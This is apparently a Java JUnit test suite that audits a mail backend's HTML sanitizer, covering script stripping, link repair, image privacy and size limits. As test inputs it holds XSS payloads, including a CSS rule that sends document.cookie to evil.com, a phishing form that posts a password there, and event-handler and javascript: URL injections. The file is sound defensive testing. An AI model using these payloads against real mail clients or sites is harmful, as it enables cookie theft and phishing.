package org.voxrox.mailbackend.util;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.junit.jupiter.api.Assertions.assertTimeoutPreemptively;

import java.io.IOException;
import java.io.InputStream;
import java.time.Duration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Objects;
import java.util.stream.Collectors;
import java.util.stream.IntStream;
import java.util.stream.Stream;

import org.jsoup.Jsoup;
import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Nested;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.Arguments;
import org.junit.jupiter.params.provider.CsvSource;
import org.junit.jupiter.params.provider.MethodSource;
import org.junit.jupiter.params.provider.ValueSource;
import org.voxrox.mailbackend.util.HtmlSanitizer.BodyTooLargeException;
import org.voxrox.mailbackend.util.HtmlSanitizer.MessageRoom;

import tools.jackson.databind.JsonNode;
import tools.jackson.databind.ObjectMapper;

/**
 * XSS / UI-redressing audit for {@link HtmlSanitizer}.
 *
 * Each test documents one concrete attack vector. If any of them passes
 * through, the backend ships potentially malicious HTML to the desktop client.
 */
class HtmlSanitizerTest {

    @Nested
    @DisplayName("Basic inputs")
    class BasicInputs {

        @Test
        @DisplayName("null -> empty string")
        void nullInputReturnsEmpty() {
            assertThat(HtmlSanitizer.sanitize(null)).isEmpty();
        }

        @Test
        @DisplayName("empty / whitespace input -> empty string")
        void blankInputReturnsEmpty() {
            assertThat(HtmlSanitizer.sanitize("")).isEmpty();
            assertThat(HtmlSanitizer.sanitize("   ")).isEmpty();
        }

        @Test
        @DisplayName("Plain HTML content passes through and is wrapped in the wrapper div")
        void plainHtmlPassesThrough() {
            String out = HtmlSanitizer.sanitize("<p>Hello <b>world</b></p>");
            assertThat(out).contains("<p>Hello <b>world</b></p>");
            assertThat(out).startsWith("<div class='mail-content-wrapper'");
        }
    }

    @Nested
    @DisplayName("XSS - script execution vectors")
    class ScriptExecution {

        @Test
        @DisplayName("<script> tag is removed")
        void stripsScriptTag() {
            String out = HtmlSanitizer.sanitize("<p>Hi</p><script>alert('xss')</script>");
            assertThat(out).doesNotContain("<script").doesNotContain("alert");
        }

        @Test
        @DisplayName("onclick event handler is removed")
        void stripsOnclickHandler() {
            String out = HtmlSanitizer.sanitize("<a href='https://example.com' onclick=\"alert(1)\">click</a>");
            assertThat(out).doesNotContain("onclick").doesNotContain("alert(1)");
        }

        @Test
        @DisplayName("onerror event handler on <img> is removed")
        void stripsOnerrorHandler() {
            String out = HtmlSanitizer.sanitize("<img src='x' onerror='alert(1)' />");
            assertThat(out).doesNotContain("onerror").doesNotContain("alert(1)");
        }

        @Test
        @DisplayName("javascript: URL in href is removed")
        void stripsJavascriptUrl() {
            String out = HtmlSanitizer.sanitize("<a href=\"javascript:alert(1)\">click</a>");
            assertThat(out).doesNotContain("javascript:").doesNotContain("alert(1)");
        }

        @Test
        @DisplayName("<iframe> is removed")
        void stripsIframe() {
            String out = HtmlSanitizer.sanitize("<iframe src='https://evil.com'></iframe>");
            assertThat(out).doesNotContain("<iframe");
        }

        @Test
        @DisplayName("<object> / <embed> are removed")
        void stripsObjectAndEmbed() {
            String out = HtmlSanitizer.sanitize("<object data='x'></object><embed src='x'/>");
            assertThat(out).doesNotContain("<object").doesNotContain("<embed");
        }

        @Test
        @DisplayName("<style> block is removed (prevents CSS-based exfiltration)")
        void stripsStyleBlock() {
            String out = HtmlSanitizer
                    .sanitize("<style>p{background:url('https://evil.com/?d='+document.cookie)}</style><p>hi</p>");
            assertThat(out).doesNotContain("<style");
        }

        @Test
        @DisplayName("<base> tag is removed (prevents base-href injection)")
        void stripsBaseTag() {
            String out = HtmlSanitizer.sanitize("<base href='https://evil.com/'><a href='/login'>click</a>");
            assertThat(out).doesNotContain("<base");
        }

        @Test
        @DisplayName("<form> + <input> (phishing) are removed")
        void stripsFormAndInput() {
            String out = HtmlSanitizer.sanitize("<form action='https://evil.com'><input name='password'/></form>");
            assertThat(out).doesNotContain("<form").doesNotContain("<input");
        }
    }

    @Nested
    @DisplayName("Links - target=_blank + rel=noopener")
    class LinkHardening {

        @Test
        @DisplayName("Link receives target=_blank and rel=noopener noreferrer nofollow")
        void addsNoopenerRel() {
            String out = HtmlSanitizer.sanitize("<a href='https://example.com'>click</a>");
            assertThat(out).contains("target=\"_blank\"");
            assertThat(out).contains("rel=\"nofollow noopener noreferrer\"");
        }

        @Test
        @DisplayName("Existing rel is overwritten (input is not trusted)")
        void overridesExistingRel() {
            String out = HtmlSanitizer.sanitize("<a href='https://example.com' rel='opener'>click</a>");
            assertThat(out).contains("rel=\"nofollow noopener noreferrer\"");
            assertThat(out).doesNotContain("rel=\"opener\"");
        }
    }

    /**
     * Mail is full of addresses that are no URI and that every browser opens. A
     * link that lost its address is dead text, and a screen reader does not call it
     * a link.
     */
    @Nested
    @DisplayName("Addresses of links that are no valid URI")
    class LinkAddresses {

        @ParameterizedTest(name = "{0}")
        @CsvSource(delimiterString = " -> ", textBlock = """
                https://example.com/a?b=1&c=2#d -> https://example.com/a?b=1&c=2#d
                https://example.com/a file.pdf -> https://example.com/a%20file.pdf
                https://example.com/?ids=1|2|3 -> https://example.com/?ids=1%7C2%7C3
                https://example.com/{{name}}?q={x} -> https://example.com/%7B%7Bname%7D%7D?q=%7Bx%7D
                https://example.com/100% -> https://example.com/100%25
                https://example.com/100%/a%20b -> https://example.com/100%25/a%20b
                https://example.com/a^b`c -> https://example.com/a%5Eb%60c
                https://example.com/a[1]?b[]=2 -> https://example.com/a%5B1%5D?b[]=2
                https://example.com/#a#b -> https://example.com/#a%23b
                https://[::1]/a -> https://[::1]/a
                https:\\\\example.com\\a?b=\\c -> https://example.com/a?b=%5Cc
                //example.com/a -> https://example.com/a
                HTTPS://Example.com/A -> https://Example.com/A
                mailto:jan@example.com?subject=Two words -> mailto:jan@example.com?subject=Two%20words
                mailto:a@example.com?subject=Order #1&body=b #2 -> mailto:a@example.com?subject=Order%20%231&body=b%20%232
                mailto:a@example.com?subject=Order%20%231 -> mailto:a@example.com?subject=Order%20%231
                mailto:a@example.com#x -> mailto:a@example.com
                tel:+420 123 456 -> tel:+420%20123%20456
                tel:*21# -> tel:*21#
                """)
        @DisplayName("What a URI cannot hold is escaped, and the link stays a link")
        void repaired(String written, String expected) {
            assertThat(hrefOf(written)).isEqualTo(expected);
        }

        /* It took 7 seconds while the scheme's handler was looked for at each link. */
        @Test
        @Timeout(value = 3, threadMode = Timeout.ThreadMode.SEPARATE_THREAD)
        @DisplayName("Tens of thousands of phone numbers are sanitized at once")
        void manyPhoneNumbers() {
            assertThat(HtmlSanitizer.sanitize("<a href=\"tel:123\">1</a>\n".repeat(80_000)))
                    .contains("href=\"tel:123\"");
        }

        @Test
        @DisplayName("Blanks around an address and line breaks inside it go away, as in a browser")
        void lineBreaks() {
            assertThat(hrefOf(" \n https://example.com/a\r\n\tb \n")).isEqualTo("https://example.com/ab");
        }

        @Test
        @DisplayName("Letters outside ASCII stay, and a blank outside it is escaped")
        void beyondAscii() {
            assertThat(hrefOf("https://example.com/\u00e9\ud83d\ude00"))
                    .isEqualTo("https://example.com/\u00e9\ud83d\ude00");
            assertThat(hrefOf("https://example.com/a\u00a0b")).isEqualTo("https://example.com/a%C2%A0b");
        }

        @Test
        @DisplayName("A quote or an angle bracket never gets to the program that opens the link")
        void quotes() {
            assertThat(hrefOf("mailto:jan@example.com&quot; &lt;x&gt; &quot;"))
                    .isEqualTo("mailto:jan@example.com%22%20%3Cx%3E%20%22");
        }

        @ParameterizedTest(name = "{0}")
        @ValueSource(strings = {"javascript:alert(1)", "java\nscript:alert(1)", " \u0001javascript:alert(1)//http://x",
                "vbscript:x", "file:///c:/x", "data:text/html,x", "ftp://example.com/a b", "ms-word:ofe|u|https://x",
                "httpsx://example.com", "\\\\server\\share", "/a b", "#a", "a b", "www.example.com", "https://",
                "{{unsubscribe}}", ""})
        @DisplayName("An address of another scheme, or of none, still makes no link")
        void refused(String written) {
            assertThat(HtmlSanitizer.sanitize("<a href=\"" + written + "\">x</a>")).contains("<a>x</a>")
                    .doesNotContain("href");
        }

        private static String hrefOf(String written) {
            return Jsoup.parseBodyFragment(HtmlSanitizer.sanitize("<a href=\"" + written + "\">x</a>")).select("a")
                    .attr("href");
        }
    }

    /** What stands where a picture is not shown. */
    @Nested
    @DisplayName("Texts of pictures that are not shown")
    class PictureTexts {

        @ParameterizedTest(name = "{0}")
        @ValueSource(strings = {"http://example.com/a.png", "cid:missing", "data:text/html;base64,PHA+", "a.png",
                "data:image/svg+xml;base64,PHN2Zz4="})
        @DisplayName("The text of the picture takes its place, so a link made of the picture has a name")
        void textTakesItsPlace(String src) {
            assertThat(HtmlSanitizer
                    .sanitize("<a href='https://example.com/'><img src='" + src + "' alt=' My &lt;order&gt; '></a>"))
                    .contains(">My &lt;order&gt;</a>").doesNotContain("<img");
        }

        @Test
        @DisplayName("A picture with no text, or an empty one, only goes away")
        void withoutText() {
            assertThat(HtmlSanitizer.sanitize("<p>a<img src='cid:x'>b<img src='cid:x' alt=' '>c</p>"))
                    .contains("<p>abc</p>");
        }

        @Test
        @DisplayName("Texts of pictures side by side stay apart, and other text is left as it is")
        void sideBySide() {
            assertThat(HtmlSanitizer.sanitize(
                    "<p>(<img src='cid:x' alt='One'><img src='cid:x'><img src='cid:x' alt='Two'>)<img src='cid:x' alt='Three'></p>"))
                    .contains("<p>(One Two)Three</p>");
        }

        @ParameterizedTest(name = "{0}")
        @CsvSource(delimiter = '|', textBlock = """
                Visit<img src='cid:x' alt='Logo'>Shop | Visit Logo Shop
                Visit <img src='cid:x' alt='Logo'> Shop | Visit Logo Shop
                <b>Visit</b><i><img src='cid:x' alt='Logo'></i><b>Shop</b> | <b>Visit</b><i> Logo </i><b>Shop</b>
                (<img src='cid:x' alt='Logo'>), Shop | (Logo), Shop
                <img src='cid:x' alt='One.'><img src='cid:x' alt='Two'> | One. Two
                <img src='cid:x' alt='One'><img src='cid:x'>two | One two
                <a><img src='cid:x' alt='One'></a><a><img src='cid:x' alt='Two'></a> | <a>One </a><a>Two</a>
                """)
        @DisplayName("The text of a picture does not run into the word beside it")
        void apartFromTheWordBeside(String html, String expected) {
            assertThat(HtmlSanitizer.sanitize("<p>" + html + "</p>")).contains("<p>" + expected + "</p>");
        }

        @ParameterizedTest(name = "{0}")
        @CsvSource(delimiter = '|', textBlock = """
                <a><img src='cid:x' alt='Facebook'> facebook</a> | <a> facebook</a>
                <a><span>Facebook</span> <img src='cid:x' alt='Facebook'></a> | <a><span>Facebook</span> </a>
                <img src='cid:x' alt='Facebook'>Facebook | Facebook
                <a><img src='cid:x' alt='Facebook'></a> Facebook | <a>Facebook</a> Facebook
                <a><img src='cid:x' alt='Shop'></a><a>Shop</a> | <a>Shop </a><a>Shop</a>
                <img src='cid:x' alt='*'><img src='cid:x' alt='*'><img src='cid:x' alt='*'> | * * *
                """)
        @DisplayName("A text that only repeats the words beside it goes, unless a link would lose its name")
        void saidOnce(String html, String expected) {
            assertThat(HtmlSanitizer.sanitize("<p>" + html + "</p>")).contains("<p>" + expected + "</p>");
        }

        @Test
        @DisplayName("Very many pictures, side by side or nested deep, are dealt with in time")
        void veryManyPictures() {
            String sideBySide = "<p>" + "<img src='cid:x' alt='a'>a ".repeat(50_000) + "</p>";
            String nested = ("<b>".repeat(100) + "<img src='cid:x' alt='a'>" + "</b>".repeat(100)).repeat(1_000);
            assertTimeoutPreemptively(Duration.ofSeconds(60), () -> {
                HtmlSanitizer.sanitize(sideBySide);
                HtmlSanitizer.sanitize(nested);
            });
        }

        @Test
        @DisplayName("A picture that waits for the reader to load it keeps its text on itself")
        void remotePictureKeepsIt() {
            assertThat(HtmlSanitizer.sanitize("<img src='https://example.com/a.png' alt='Shop'>"))
                    .contains("alt=\"Shop\"").doesNotContain(">Shop");
        }
    }

    @Nested
    @DisplayName("Default privacy hardening")
    class DefaultPrivacyHardening {

        @Test
        @DisplayName("Inline style from untrusted HTML is fully stripped")
        void stripsInlineStyleCompletely() {
            String out = HtmlSanitizer.sanitize(
                    "<div style='color:red; position:fixed; background:url(https://evil.test/pixel)'>text</div>");

            assertThat(out).contains("<div>text</div>");
            assertThat(out).doesNotContain("color:red").doesNotContain("position").doesNotContain("background:url")
                    .doesNotContain("evil.test");
        }

        @Test
        @DisplayName("Remote https image is preserved inertly (data-voxrox-remote-src, no live src)")
        void preservesRemoteHttpsImagesInertly() {
            String url = "https://tracker.example.test/pixel.png";
            String out = HtmlSanitizer.sanitize("<p>hi</p><img src='" + url + "' alt='x'>");

            assertThat(out).contains("<p>hi</p>");
            assertThat(out).contains("<img").contains("data-voxrox-remote-src=\"" + url + "\"");
            // Inert at rest: the persisted body must never carry a live remote src. A
            // live src is always space-separated from the tag/previous attribute, so a
            // leading space distinguishes it from the data-*-remote-src attribute.
            assertThat(out).doesNotContain(" src=\"http");
        }

        @Test
        @DisplayName("Remote http (cleartext) image is dropped entirely — no opt-in path")
        void dropsRemoteHttpImages() {
            String out = HtmlSanitizer.sanitize("<p>hi</p><img src='http://tracker.example.test/pixel.png' alt='x'>");

            assertThat(out).contains("<p>hi</p>");
            assertThat(out).doesNotContain("<img").doesNotContain("tracker.example.test");
        }

        @Test
        @DisplayName("Unresolved CID images are dropped (no matching inline part)")
        void dropsUnresolvedCidImages() {
            String out = HtmlSanitizer.sanitize("<img src='cid:logo-123' alt='Logo'>");

            assertThat(out).doesNotContain("<img").doesNotContain("cid:");
        }

        @Test
        @DisplayName("CID images are rewritten to their inlined data: URI")
        void resolvesCidImagesFromInlineMap() {
            String dataUri = "data:image/png;base64,iVBORw0KGgo=";
            String out = HtmlSanitizer.sanitize("<img src='cid:Logo-123' alt='Logo'>",
                    new MessageRoom(Map.of("logo-123", dataUri)));

            assertThat(out).contains("<img").contains("src=\"" + dataUri + "\"").contains("alt=\"Logo\"");
        }

        @Test
        @DisplayName("The body carries no white space around it")
        void trimsTheBody() {
            assertThat(HtmlSanitizer.sanitize("\n <p>x</p>\n "))
                    .isEqualTo("<div class='mail-content-wrapper' style='all: revert;'><p>x</p></div>");
            // An element the safelist drops leaves a blank behind the last one kept.
            assertThat(HtmlSanitizer.sanitize("<math><col><a>x</a>"))
                    .isEqualTo("<div class='mail-content-wrapper' style='all: revert;'><a>x</a></div>");
            // Laid out once, at the end: twice would leave a blank before the text.
            assertThat(HtmlSanitizer.sanitize("<svg><br>text"))
                    .isEqualTo("<div class='mail-content-wrapper' style='all: revert;'><br>\ntext</div>");
        }

        @Test
        @DisplayName("Safe inline data:image sources are preserved")
        void keepsDataImageSources() {
            String out = HtmlSanitizer.sanitize("<img src='data:image/png;base64,iVBORw0KGgo=' alt='inline'>");

            assertThat(out).contains("<img").contains("src=\"data:image/png;base64,iVBORw0KGgo=\"")
                    .contains("alt=\"inline\"");
        }

        @Test
        @DisplayName("Non-image data: sources are removed")
        void stripsNonImageDataSources() {
            String out = HtmlSanitizer.sanitize("<img src='data:text/html;base64,PHNjcmlwdD4=' alt='x'>");

            assertThat(out).doesNotContain("<img").doesNotContain("data:text/html");
        }

        @Test
        @DisplayName("FTP links lose their href; no safe scheme is invented")
        void stripsUnsupportedLinkProtocols() {
            String out = HtmlSanitizer.sanitize("<a href='ftp://example.com/file'>file</a>");

            assertThat(out).contains("<a>file</a>");
            assertThat(out).doesNotContain("ftp://");
        }
    }

    /** What the cap of a body's bytes does not bound (IMAP/SMTP audit B1-37). */
    @Nested
    @DisplayName("What a body may grow to")
    class Limits {

        private static final int MIB = 1024 * 1024;
        private static final String PICTURE = "data:image/png;base64,";

        @Test
        @DisplayName("A picture named very many times is shown as long as the message has room for it")
        void pictureNamedManyTimes() {
            MessageRoom images = new MessageRoom(Map.of("p", PICTURE + "A".repeat(100_000)));

            String out = HtmlSanitizer.sanitize("<p>Hello.</p>" + "<img src='cid:p'>".repeat(1_000), images);

            assertThat(out).contains("Hello.").hasSizeBetween(12 * MIB - 200_000, 12 * MIB + 200_000);
        }

        @Test
        @DisplayName("Every picture kept for a message is shown, and a small one each time it is named")
        void honestPictures() {
            // As large and as many as MimePartExtractor keeps, and a logo.
            Map<String, String> pictures = new HashMap<>(Map.of("logo", PICTURE + "L".repeat(8_000)));
            for (int i = 0; i < 4; i++) {
                pictures.put("photo" + i, PICTURE + "A".repeat(2 * MIB / 3 * 4) + i);
            }
            String logo = "<img src='cid:logo'>";

            String out = HtmlSanitizer.sanitize(
                    logo.repeat(3) + "<img src='cid:photo0'><img src='cid:photo1'>"
                            + "<img src='cid:photo2'><img src='cid:photo3'>" + logo.repeat(2),
                    new MessageRoom(pictures));

            assertThat(out.split("<img ", -1)).hasSize(10);
        }

        @Test
        @DisplayName("The texts of one message share the room for pictures")
        void textsShareTheRoom() {
            MessageRoom images = new MessageRoom(Map.of("p", PICTURE + "A".repeat(7 * MIB)));

            assertThat(HtmlSanitizer.sanitize("<img src='cid:p'>", images)).contains("<img");
            assertThat(HtmlSanitizer.sanitize("<img src='cid:p'>", images)).doesNotContain("<img");
        }

        @Test
        @DisplayName("They share the room for elements and the one for characters")
        void textsShareTheRest() {
            MessageRoom elements = new MessageRoom(Map.of());
            String many = "<b>x</b>".repeat(140_000);
            HtmlSanitizer.sanitize(many, elements);
            HtmlSanitizer.sanitize(many, elements);
            assertThatThrownBy(() -> HtmlSanitizer.sanitize(many, elements)).isInstanceOf(BodyTooLargeException.class);
            assertThat(HtmlSanitizer.escapePlainText("No elements.", elements)).contains("No elements.");

            MessageRoom characters = new MessageRoom(Map.of());
            String plain = "&".repeat(MIB);
            HtmlSanitizer.escapePlainText(plain, characters);
            HtmlSanitizer.sanitize("<p>" + plain, characters);
            HtmlSanitizer.escapePlainText(plain, characters);
            assertThatThrownBy(() -> HtmlSanitizer.escapePlainText(plain, characters))
                    .isInstanceOf(BodyTooLargeException.class);
        }

        @Test
        @DisplayName("Only so many addresses of a message's plain texts are links, and the others stay as text")
        void plainLinksAreBounded() {
            MessageRoom room = new MessageRoom(Map.of());
            String addresses = "http://a\n".repeat(60_000);

            String first = HtmlSanitizer.escapePlainText(addresses, room);
            String second = HtmlSanitizer.escapePlainText(addresses, room);

            assertThat(first.split("<a href", -1)).hasSize(60_001);
            assertThat(second.split("<a href", -1)).hasSize(40_001);
            assertThat(second.endsWith("</a>\n" + "http://a\n".repeat(20_000) + "</pre></div>")).isTrue();
        }

        @Test
        @DisplayName("A text is charged for the parse that made the most, not for what is left of it")
        void whatIsDroppedCounts() {
            MessageRoom room = new MessageRoom(Map.of());
            String dropped = "<wbr>".repeat(200_000) + "x";

            assertThat(HtmlSanitizer.sanitize(dropped, room)).doesNotContain("<wbr>");
            assertThatThrownBy(() -> HtmlSanitizer.sanitize(dropped, room)).isInstanceOf(BodyTooLargeException.class);
        }

        @Test
        @DisplayName("The largest texts and all the pictures of a message fit together")
        void largestTextWithPictures() {
            Map<String, String> pictures = new HashMap<>();
            StringBuilder html = new StringBuilder(
                    "<p>An ordinary sentence of some fifty letters here.</p>".repeat(8 * MIB / 55));
            for (int i = 0; i < 4; i++) {
                pictures.put("photo" + i, PICTURE + "A".repeat(2 * MIB / 3 * 4) + i);
                html.append("<img src='cid:photo").append(i).append("'>");
            }

            assertThat(HtmlSanitizer.sanitize(html.toString(), new MessageRoom(pictures)).split("<img ", -1))
                    .hasSize(5);
        }

        @ParameterizedTest(name = "{0}")
        @MethodSource("org.voxrox.mailbackend.util.HtmlSanitizerTest#tooLarge")
        @DisplayName("HTML that would take too much memory is refused, and not blocked as unsafe")
        void tooLarge(String shape, String html) {
            assertThatThrownBy(() -> HtmlSanitizer.sanitize(html)).isInstanceOf(BodyTooLargeException.class);
        }

        @Test
        @DisplayName("Elements that are closed count once, up to the limit")
        void closedElementsUpToTheLimit() {
            assertThat(HtmlSanitizer.sanitize("<b>x</b>".repeat(299_000)).split("<b>", -1)).hasSize(299_001);
        }

        @Test
        @DisplayName("So is a plain text that grows too much once it is escaped, and one of many addresses is shown")
        void plainTextTooLarge() {
            assertThatThrownBy(() -> HtmlSanitizer.escapePlainText("&".repeat(5 * MIB)))
                    .isInstanceOf(BodyTooLargeException.class);
            assertThat(HtmlSanitizer.escapePlainText("http://a ".repeat(8 * MIB / 9))).hasSizeGreaterThan(8 * MIB);
        }

        @Test
        @DisplayName("An ordinary text of the largest size is shown whole")
        void largeButOrdinary() {
            String paragraph = "<p>An ordinary sentence of some fifty letters here.</p>";
            String html = paragraph.repeat(8 * MIB / paragraph.length());
            String plain = "An ordinary line.\n".repeat(8 * MIB / 18);

            // Without the texts in the failure, which would hold megabytes.
            assertThat(HtmlSanitizer.sanitize(html).replace("\n", "").contains(html)).isTrue();
            assertThat(HtmlSanitizer.escapePlainText(plain).contains(plain)).isTrue();
        }
    }

    static Stream<Arguments> tooLarge() {
        String formatting = "<b><i><u><s><big><code><em><font><small><strike><strong><tt>";
        String attributes = IntStream.range(0, 400).mapToObj(i -> " a" + i).collect(Collectors.joining());
        return Stream.of(Arguments.of("elements", "<b>x</b>".repeat(600_000)),
                Arguments.of("comments", "<!>".repeat(600_000)),
                Arguments.of("texts between end tags that close nothing", "x</i>".repeat(700_000)),
                Arguments.of("elements the parser adds", "<p>" + formatting + "x" + "<p>x".repeat(100_000)),
                Arguments.of("attributes", ("<p" + attributes + ">").repeat(1_500)),
                Arguments.of("characters", "&".repeat(5 * 1024 * 1024)));
    }

    @Nested
    @DisplayName("Plain-text bodies (F3)")
    class PlainText {

        @Test
        @DisplayName("Literal markup-like sequences are escaped, not dropped")
        void escapesLiteralAngleBrackets() {
            String out = HtmlSanitizer.escapePlainText("if a<b and c>d then x&y");

            assertThat(out).contains("a&lt;b and c&gt;d").contains("x&amp;y");
            assertThat(out).startsWith("<div class='mail-content-wrapper'").contains("<pre>");
            assertThat(out).doesNotContain("<b and");
        }

        @Test
        @DisplayName("A tag-like line is not interpreted as HTML")
        void doesNotDropTagLikeContent() {
            String out = HtmlSanitizer.escapePlainText("<not-a-real-tag>keep me</not-a-real-tag>");

            assertThat(out).contains("&lt;not-a-real-tag&gt;keep me&lt;/not-a-real-tag&gt;");
        }

        @Test
        @DisplayName("null / blank -> empty string")
        void blankReturnsEmpty() {
            assertThat(HtmlSanitizer.escapePlainText(null)).isEmpty();
            assertThat(HtmlSanitizer.escapePlainText("   ")).isEmpty();
        }

        @Test
        @DisplayName("A bare URL becomes an openable link (F4)")
        void linkifiesBareUrl() {
            String out = HtmlSanitizer.escapePlainText("See https://example.com/a/b for details");

            assertThat(out).contains("<a href=\"https://example.com/a/b\">https://example.com/a/b</a>");
            assertThat(out).contains("See ").contains(" for details");
        }

        @Test
        @DisplayName("What stands before, between and after the links is escaped")
        void escapesTheTextAroundLinks() {
            String link = "<a href=\"https://example.com/\">https://example.com/</a>";

            assertThat(HtmlSanitizer
                    .escapePlainText("<b>x</b> & https://example.com/ <i>y</i> https://example.com/ <u>z</u>"))
                    .isEqualTo("<div class='mail-content-wrapper' style='all: revert;'><pre>"
                            + "&lt;b&gt;x&lt;/b&gt; &amp; " + link + " &lt;i&gt;y&lt;/i&gt; " + link
                            + " &lt;u&gt;z&lt;/u&gt;</pre></div>");
        }

        @Test
        @DisplayName("Sentence punctuation and a wrapping bracket stay outside the link")
        void keepsPunctuationOutsideTheLink() {
            String out = HtmlSanitizer.escapePlainText("Read (http://example.com/x), then stop.");

            assertThat(out).contains("(<a href=\"http://example.com/x\">http://example.com/x</a>), then stop.");
        }

        @Test
        @DisplayName("A query string keeps its parameters, escaped in both href and text")
        void escapesAmpersandsInsideTheUrl() {
            String out = HtmlSanitizer.escapePlainText("https://example.com/s?a=1&b=2");

            assertThat(out).contains("<a href=\"https://example.com/s?a=1&amp;b=2\">");
            assertThat(out).doesNotContain("?a=1&b=2\"");
        }

        @Test
        @DisplayName("Only http(s) is linkified — no other scheme is invented")
        void ignoresNonHttpSchemes() {
            String out = HtmlSanitizer
                    .escapePlainText("javascript:alert(1) file:///c:/x data:text/html,x ftp://example.com/f");

            assertThat(out).doesNotContain("<a ");
            assertThat(out).contains("javascript:alert(1)").contains("ftp://example.com/f");
        }

        @Test
        @DisplayName("A quote in the text cannot break out of the generated href")
        void cannotBreakOutOfTheHrefAttribute() {
            String out = HtmlSanitizer.escapePlainText("https://example.com/a\" onmouseover=\"alert(1)");

            // The link ends at the quote, so what follows is inert text inside <pre>
            // rather than an attribute of the anchor.
            assertThat(out)
                    .contains("<a href=\"https://example.com/a\">https://example.com/a</a>\" onmouseover=\"alert(1)");
        }
    }

    @Test
    @DisplayName("A draft of plain text is stored as the frontend's vectors have it")
    void draftVectors() throws IOException {
        JsonNode file;
        try (InputStream in = HtmlSanitizerTest.class.getResourceAsStream("/text/draft-text-vectors.json")) {
            file = new ObjectMapper().readTree(Objects.requireNonNull(in, "draft-text-vectors.json"));
        }
        assertThat(file.get("vectors")).isNotEmpty();
        for (JsonNode vector : file.get("vectors")) {
            assertThat(HtmlSanitizer.escapePlainText(vector.get("text").asString())).as(vector.get("why").asString())
                    .isEqualTo(vector.get("stored").asString());
        }
    }

    @Test
    @DisplayName("Plain text that begins with an empty line keeps it when it is parsed")
    void plainTextBeginningWithAnEmptyLine() {
        String wrapper = "<div class='mail-content-wrapper' style='all: revert;'><pre>";

        // A parser drops one line end right after <pre>.
        assertThat(HtmlSanitizer.escapePlainText("\n\n-- \nJan")).isEqualTo(wrapper + "\n\n\n-- \nJan</pre></div>");
        assertThat(HtmlSanitizer.escapePlainText("\r\nJan")).isEqualTo(wrapper + "\n\r\nJan</pre></div>");
        assertThat(HtmlSanitizer.escapePlainText(" \nJan")).isEqualTo(wrapper + " \nJan</pre></div>");
    }

    @Nested
    @DisplayName("Failure fallback")
    class FallbackBehavior {

        @Test
        @DisplayName("Extremely long input does not throw — it is just cleaned up")
        void verylongInputDoesNotThrow() {
            String bomb = "<p>" + "x".repeat(100_000) + "</p>";
            assertThat(HtmlSanitizer.sanitize(bomb)).contains("<p>");
        }

        @Test
        @DisplayName("HTML the parser fails on comes out as nothing, not as a sentence of the app")
        void htmlTheParserFailsOn() {
            assertThat(HtmlSanitizer.sanitize("<blockquote><p/><big>".repeat(1_000))).isEmpty();
        }
    }

    @Nested
    @DisplayName("CID reference extraction")
    class CidReferences {

        @Test
        @DisplayName("Extracts and normalizes cid: references across quote styles")
        void extractsReferencedCids() {
            String html = "<img src=\"cid:Logo\"><img src='cid:pic@host'><img src=cid:banner>";

            assertThat(HtmlSanitizer.referencedCids(html)).containsExactlyInAnyOrder("logo", "pic@host", "banner");
        }

        /**
         * RFC 2392 asks for the percent form of what a URL cannot hold, an attribute
         * may hold character references, and neither found its picture, which was then
         * neither shown nor told.
         */
        @Test
        @DisplayName("A Content-ID written with escapes, character references or a space finds its picture")
        void encodedReferences() {
            for (String written : List.of("a%40x", "a%40X", "a&#64;x", "a&#x40;x", "a@x")) {
                assertThat(shows(written, "a@x")).as(written).isTrue();
            }
            assertThat(shows("my%20logo@x", "my logo@x")).isTrue();
            assertThat(shows("my logo@x", "my logo@x")).isTrue();
            assertThat(shows("a+b@x", "a+b@x")).isTrue();
            assertThat(shows("a+b%40x", "a+b@x")).as("a plus is not a space").isTrue();
            assertThat(shows("%C3%A9@x", "\u00e9@x")).isTrue();
        }

        @Test
        @DisplayName("A Content-ID that holds an escape itself is found as it is written, before its decoded form")
        void referenceWrittenAsItIs() {
            assertThat(shows("a%40x", "a%40x")).isTrue();
            assertThat(shows("50%@x", "50%@x")).as("no escape at all").isTrue();
            String both = HtmlSanitizer.sanitize("<img src='cid:a%40x'>", new MessageRoom(
                    Map.of("a%40x", "data:image/png;base64,AAAA", "a@x", "data:image/png;base64,BBBB")));
            assertThat(both).contains("AAAA").doesNotContain("BBBB");
        }

        /** Collected and put into the text, as one reading of a message does it. */
        private static boolean shows(String written, String contentId) {
            String html = "<img src=\"cid:" + written + "\">";
            return HtmlSanitizer.referencedCids(html).contains(contentId) && HtmlSanitizer
                    .sanitize(html, new MessageRoom(Map.of(contentId, "data:image/png;base64,AAAA"))).contains("AAAA");
        }

        @Test
        @DisplayName("Returns empty for a body with no cid: reference")
        void noCidReferences() {
            assertThat(HtmlSanitizer.referencedCids("<p>hi <a href='https://x.test'>link</a></p>")).isEmpty();
            assertThat(HtmlSanitizer.referencedCids("")).isEmpty();
        }
    }
}
